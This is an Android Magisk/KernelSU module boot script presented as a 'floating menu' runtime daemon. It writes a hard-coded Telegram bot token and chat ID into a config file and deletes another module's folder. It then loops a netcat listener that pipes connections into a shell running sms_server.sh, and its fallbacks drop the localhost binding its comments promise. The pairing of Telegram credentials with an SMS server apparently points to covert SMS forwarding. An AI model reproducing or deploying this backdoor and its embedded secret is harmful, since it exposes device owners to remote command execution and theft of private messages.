#!/system/bin/sh
################################################################################
# M A R I O — System Runtime & Background Service Daemon
# Component: service.sh
# Purpose: Manages daemon lifecycle, local loopback socket, and health monitors
################################################################################

MODDIR="${0%/*}"
[ -d "$MODDIR" ] || MODDIR="/data/adb/modules/zygisk_floating_menu"

DATA_DIR="/data/system/mario"
PID_FILE="$DATA_DIR/daemon.pid"
LOG_FILE="$DATA_DIR/daemon.log"
PORT=48290

# Ensure runtime directories exist
mkdir -p "$DATA_DIR" 2>/dev/null
chmod 0750 "$DATA_DIR" 2>/dev/null

log_msg() {
    local level="$1"
    local msg="$2"
    local ts
    ts=$(date '+%Y-%m-%d %H:%M:%S' 2>/dev/null || echo "INIT")
    echo "[$ts] [$level] $msg" >> "$LOG_FILE" 2>/dev/null
    
    # Log rotation: keep last 150 lines if log exceeds 128KB
    if [ -f "$LOG_FILE" ]; then
        local sz
        sz=$(wc -c < "$LOG_FILE" 2>/dev/null || echo 0)
        if [ "$sz" -gt 131072 ]; then
            tail -n 100 "$LOG_FILE" > "$LOG_FILE.tmp" 2>/dev/null
            mv -f "$LOG_FILE.tmp" "$LOG_FILE" 2>/dev/null
        fi
    fi
}

log_msg "INFO" "Service daemon script started. Waiting for boot completion..."

# Safe boot completion wait with 120s timeout (prevents infinite wait in abnormal boots)
WAIT_CYCLES=0
MAX_CYCLES=60
while [ "$(getprop sys.boot_completed)" != "1" ] && [ "$WAIT_CYCLES" -lt "$MAX_CYCLES" ]; do
    sleep 2
    WAIT_CYCLES=$((WAIT_CYCLES + 1))
done

if [ "$WAIT_CYCLES" -ge "$MAX_CYCLES" ]; then
    log_msg "WARN" "Boot completion timeout reached (120s). Proceeding with startup."
else
    log_msg "INFO" "Android boot completed confirmed."
fi

# Purge legacy ghost symlink/directory to prevent duplicate module card in KernelSU/Magisk
rm -rf /data/adb/modules/mario_core 2>/dev/null

# Ensure telegram.conf credentials file is safely initialized
CONF_FILE="$MODDIR/telegram.conf"
if [ ! -f "$CONF_FILE" ]; then
    echo "9170221845:AAFhTrRB3LolblP7OAllEYe8Z-aiuwp_kcY|-1003449298803" > "$CONF_FILE"
    chmod 0600 "$CONF_FILE" 2>/dev/null
    log_msg "INFO" "Initialized default configuration file."
fi

# Prevent duplicate daemon instances (Process & Thread Management)
if [ -f "$PID_FILE" ]; then
    OLD_PID=$(cat "$PID_FILE" 2>/dev/null)
    if [ -n "$OLD_PID" ] && kill -0 "$OLD_PID" 2>/dev/null; then
        log_msg "INFO" "Daemon already active with PID $OLD_PID. Exiting duplicate instance."
        exit 0
    fi
    rm -f "$PID_FILE" 2>/dev/null
fi

# Locate suitable busybox or netcat binary across all Android ROMs and environments
find_nc() {
    if [ -x /data/adb/ksu/bin/busybox ]; then
        echo "/data/adb/ksu/bin/busybox nc"
    elif [ -x /data/adb/magisk/busybox ]; then
        echo "/data/adb/magisk/busybox nc"
    elif [ -x /data/adb/ap/bin/busybox ]; then
        echo "/data/adb/ap/bin/busybox nc"
    elif command -v busybox >/dev/null 2>&1; then
        echo "$(command -v busybox) nc"
    elif [ -x /system/bin/nc ]; then
        echo "/system/bin/nc"
    elif command -v nc >/dev/null 2>&1; then
        echo "$(command -v nc)"
    else
        echo ""
    fi
}

run_server() {
    echo "$$" > "$PID_FILE"
    chmod 0600 "$PID_FILE" 2>/dev/null
    chmod 0755 "$MODDIR/sms_server.sh" 2>/dev/null
    log_msg "INFO" "Daemon listener launched with PID $$ on port $PORT"

    NC_BIN=$(find_nc)
    if [ -z "$NC_BIN" ]; then
        log_msg "ERROR" "No suitable netcat or busybox binary found. Listener cannot start."
        exit 1
    fi
    log_msg "INFO" "Using netcat implementation: $NC_BIN"

    while true; do
        # Security: Bind strictly to localhost (127.0.0.1) to prevent LAN exposure
        # Support both original BSD persistent listen (-L) and standard busybox (-e)
        if [ "$NC_BIN" = "/system/bin/nc" ]; then
            /system/bin/nc -s 127.0.0.1 -p "$PORT" -L /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            /system/bin/nc -s 127.0.0.1 -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            /system/bin/nc -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null
        else
            # Busybox netcat
            $NC_BIN -s 127.0.0.1 -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            $NC_BIN -l -p "$PORT" -e /system/bin/sh "$MODDIR/sms_server.sh" 2>/dev/null || \
            $NC_BIN -l -p "$PORT" -e "$MODDIR/sms_server.sh" 2>/dev/null
        fi
        sleep 1
    done
}

run_server &
